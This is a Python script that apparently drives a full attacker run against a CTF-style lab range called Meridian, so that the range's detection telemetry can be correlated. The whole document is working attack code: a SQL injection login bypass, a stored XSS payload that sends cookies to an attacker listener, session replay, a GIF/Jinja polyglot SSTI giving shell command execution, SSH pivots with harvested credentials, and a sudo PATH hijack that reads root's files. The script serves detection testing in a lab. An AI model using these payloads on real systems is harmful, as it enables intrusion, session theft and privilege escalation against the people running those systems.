#!/usr/bin/env python3
"""Faithful attacker run for the detection matrix. Unlike solve_all.py (which
takes shortcuts to prove flag capture — e.g. it reads the host pcap copy and
never actually spawns a shell), this script performs the *on-host* attacker
actions that are supposed to generate defender telemetry, and timestamps each so
the events can be correlated in alerts.json / eve.json.

Reaches the range through the same DMZ tunnel the solver uses:
    MERIDIAN_PORTAL=http://127.0.0.1:8080   MERIDIAN_INTERNAL_SSH=127.0.0.1:2022
    MERIDIAN_OPERATOR=127.0.0.1
"""
import datetime
import re
import sys
import time
from pathlib import Path

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, ValueError):
        pass

sys.path.insert(0, str(Path(__file__).resolve().parent))
import solve_all as S  # noqa: E402
import requests  # noqa: E402
import yaml  # noqa: E402

REPO = Path(__file__).resolve().parents[1]
SEC = yaml.safe_load((REPO / "artifacts" / "out" / "secrets.generated.yml").read_text(encoding="utf-8"))
PW = {"svc-sync": SEC["svc_sync_password"], "ops-deploy": SEC["ops_deploy_password"],
      "svc-admin": SEC["svc_admin_password"]}


def ts():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def stage(n, label):
    print(f"\n=== STAGE {n} @ {ts()} — {label} ===", flush=True)


def main():
    print(f"[T0] attack start {ts()}", flush=True)

    # ---- Stage 1: SQLi auth bypass (POST body carries the injection) ----
    stage(1, "SQLi auth bypass on /login")
    sess = S.http_session()
    r = sess.post(f"{S.PORTAL}/login", data={"username": "agent01' -- ", "password": "x"},
                  timeout=15)
    print(f"  login status={r.status_code} agent_portal={'Welcome back' in r.text}")

    # ---- Stage 2a: stored XSS payload saved to a shipment note ----
    stage("2a", "stored XSS note_create")
    xss = ("<script>new Image().src='http://%s:8099/x?c='+encodeURIComponent(document.cookie)</script>"
           % S.OPERATOR)
    sess.post(f"{S.PORTAL}/portal/shipment/MRD-48213/notes", data={"body": xss}, timeout=15)
    print("  note posted (XSS payload)")

    # ---- Stage 2b: steal the admin-bot cookie, replay with a non-browser client ----
    stage("2b", "admin cookie theft + replay to /admin/dashboard")
    stolen = None
    import urllib.parse
    with S.ExfilListener(8099) as lst:
        sess.post(f"{S.PORTAL}/portal/shipment/MRD-48213/notes", data={"body": xss}, timeout=15)
        for _ in range(90):
            for path in lst.captured:
                q = urllib.parse.parse_qs(urllib.parse.urlparse(path).query)
                cookie = urllib.parse.unquote(q.get("c", [""])[0])
                m = re.search(r"session=([^;]+)", cookie)
                if m:
                    stolen = m.group(1)
                    break
            if stolen:
                break
            time.sleep(2)
    admin = requests.Session()  # default UA = python-requests (non-browser)
    if stolen:
        admin.cookies.set("session", stolen, domain=S.PORTAL_HOST)
    r = admin.get(f"{S.PORTAL}/admin/dashboard", timeout=15)
    wm = re.search(r"MERIDIAN\{web_[^}]+\}", r.text)
    print(f"  cookie_stolen={bool(stolen)} admin_dashboard={r.status_code} web_flag={bool(wm)}")

    # ---- Stage 3: polyglot upload -> SSTI -> command execution (spawns a shell) ----
    stage(3, "polyglot SSTI -> RCE (os.popen spawns /bin/sh under gunicorn)")
    # The preview sink render_template_string() executes this as the portal user.
    cmd = ("id; echo MARKER_SSTI; "
           "cat /var/backups/ops/*.pcap > /dev/null 2>&1; "
           "ls -la /var/backups/ops 2>&1 | head")
    jinja = "{{ cycler.__init__.__globals__.os.popen(%r).read() }}" % cmd
    poly = b"GIF89a" + bytes([1, 0, 1, 0, 0, 0, 0]) + jinja.encode()
    up = admin.post(f"{S.PORTAL}/admin/upload",
                    files={"template": ("rce.gif", poly, "image/gif")}, timeout=15)
    # follow the redirect to the preview (the SSTI sink)
    prev = admin.get(up.url if up.history else f"{S.PORTAL}/admin/preview/rce.gif", timeout=15)
    body = prev.text
    ran = "uid=" in body
    print(f"  upload={up.status_code} preview={prev.status_code} rce_executed={ran}")
    if ran:
        m = re.search(r"uid=\d+\(([^)]+)\)", body)
        print(f"  shell ran as: {m.group(1) if m else '?'}")

    # ---- Stage 4: the backup read is the cat above (as the portal user) ----
    stage(4, "portal reads the ops backup capture (/var/backups/ops)")
    print("  (read attempted via the Stage-3 shell; see auditd meridian_file)")

    # ---- Stage 5: lateral SSH pivot into internal as svc-sync -> user flag ----
    stage(5, "pivot ssh svc-sync@internal -> user.txt")
    st, out, _ = S.issh("svc-sync", PW["svc-sync"], "cat ~/user.txt")
    print(f"  rc={st} user_flag={out.strip()}")

    # ---- Stage 6: git-history credential recovery (repo read) + account pivot ----
    stage(6, "svc-sync reads /opt/src/meridian-infra (git history) + pivot to ops-deploy")
    st, out, _ = S.issh("svc-sync", PW["svc-sync"],
                        "git -C /opt/src/meridian-infra log -p -- deploy/release.sh | head -40")
    print(f"  repo_read rc={st} creds_found={'OPS_DEPLOY_PW' in out}")
    # the actual pivot: a fresh SSH login as ops-deploy from the DMZ
    st, out, _ = S.issh("ops-deploy", PW["ops-deploy"], "id")
    print(f"  ops-deploy login rc={st} {out.strip()}")

    # ---- Stage 7: vault unlock (exec) + pivot to svc-admin ----
    stage(7, "ops-deploy executes /opt/vault/unlock.py + pivot to svc-admin")
    st, out, _ = S.issh("ops-deploy", PW["ops-deploy"],
                        f"python3 /opt/vault/unlock.py {SEC['vault_pin']} /opt/vault/secrets.bin")
    print(f"  vault rc={st} svc-admin_cred={'svc-admin' in out}")
    st, out, _ = S.issh("svc-admin", PW["svc-admin"], "id")
    print(f"  svc-admin login rc={st} {out.strip()}")

    # ---- Stage 8: sudo PATH hijack -> root ----
    stage(8, "svc-admin sudo PATH hijack of meridian-maint -> /root/root.txt")
    exploit = (
        "set -e; d=$(mktemp -d); "
        "printf '#!/bin/bash\\ncp /root/root.txt '$d'/r.txt; chmod 644 '$d'/r.txt\\n' > $d/tar; "
        "chmod +x $d/tar; PATH=$d:$PATH sudo /usr/local/bin/meridian-maint >/dev/null 2>&1 || true; "
        "cat $d/r.txt"
    )
    st, out, _ = S.issh("svc-admin", PW["svc-admin"], exploit)
    print(f"  rc={st} root_flag={out.strip()}")

    print(f"\n[T1] attack end {ts()}", flush=True)


if __name__ == "__main__":
    main()
